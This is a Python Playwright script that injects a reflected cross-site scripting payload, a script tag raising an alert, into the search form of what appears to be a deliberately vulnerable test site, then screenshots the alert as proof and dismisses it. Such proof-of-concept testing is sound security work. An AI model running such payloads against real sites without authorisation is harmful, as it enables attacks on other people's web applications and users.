import asyncio
import time
import os
import pyautogui
from pathlib import Path
from playwright.async_api import async_playwright
import subprocess

async def main():
    async with async_playwright() as p:
        browser = await p.chromium.launch(headless=False)
        context = await browser.new_context()
        page = await context.new_page()

        await page.goto("http://testphp.vulnweb.com/search.php")

        alert_detected = False
        alert_message = None
        script_dir = Path(__file__).resolve().parent

        def handle_dialog(dialog):
            nonlocal alert_detected, alert_message
            alert_detected = True
            alert_message = dialog.message
            print(f"[+] Alert triggered with message: {dialog.message}")

            screenshot_path = script_dir / "delayed_alert.png"
            try:
                time.sleep(0.12)
                bounds = None
                for app in ["Chromium", "Google Chrome", "Microsoft Edge", "Brave Browser"]:
                    try:
                        subprocess.run(["osascript", "-e", f'tell application "{app}" to activate'], check=False)
                        res = subprocess.run(
                            ["osascript", "-e", f'tell application "{app}" to get bounds of window 1'],
                            capture_output=True, text=True, timeout=2
                        )
                        out = res.stdout.strip().replace("{", "").replace("}", "")
                        parts = [int(p.strip()) for p in out.split(",") if p.strip()]
                        if len(parts) == 4:
                            x, y, right, bottom = parts
                            width, height = right - x, bottom - y
                            if width > 0 and height > 0:
                                bounds = (x, y, width, height)
                                break
                    except Exception:
                        continue

                if bounds:
                    img = pyautogui.screenshot(region=bounds)
                else:
                    img = pyautogui.screenshot()

                img.save(str(screenshot_path))
                print(f"✅ Screenshot captured during alert visibility: {screenshot_path}")
            except Exception as e:
                print(f"⚠️ Screenshot failed: {e}")

            async def dismiss_later():
                try:
                    await asyncio.sleep(0.2)
                    await dialog.dismiss()
                    print("✅ Alert dismissed programmatically")
                except Exception as e:
                    print(f"⚠️ Dismiss failed: {e}")

            asyncio.create_task(dismiss_later())

        page.on('dialog', handle_dialog)

        payload = "\"><script>alert(\"XSS\")</script>"
        await page.fill('input[name="searchFor"]', payload)
        try:
            await page.press('input[name="searchFor"]', 'Enter')
        except:
            await page.evaluate("document.querySelector('form').submit()")

        await page.wait_for_timeout(1500)

        if not alert_detected:
            print("❌ No alert detected")
        await browser.close()

asyncio.run(main())
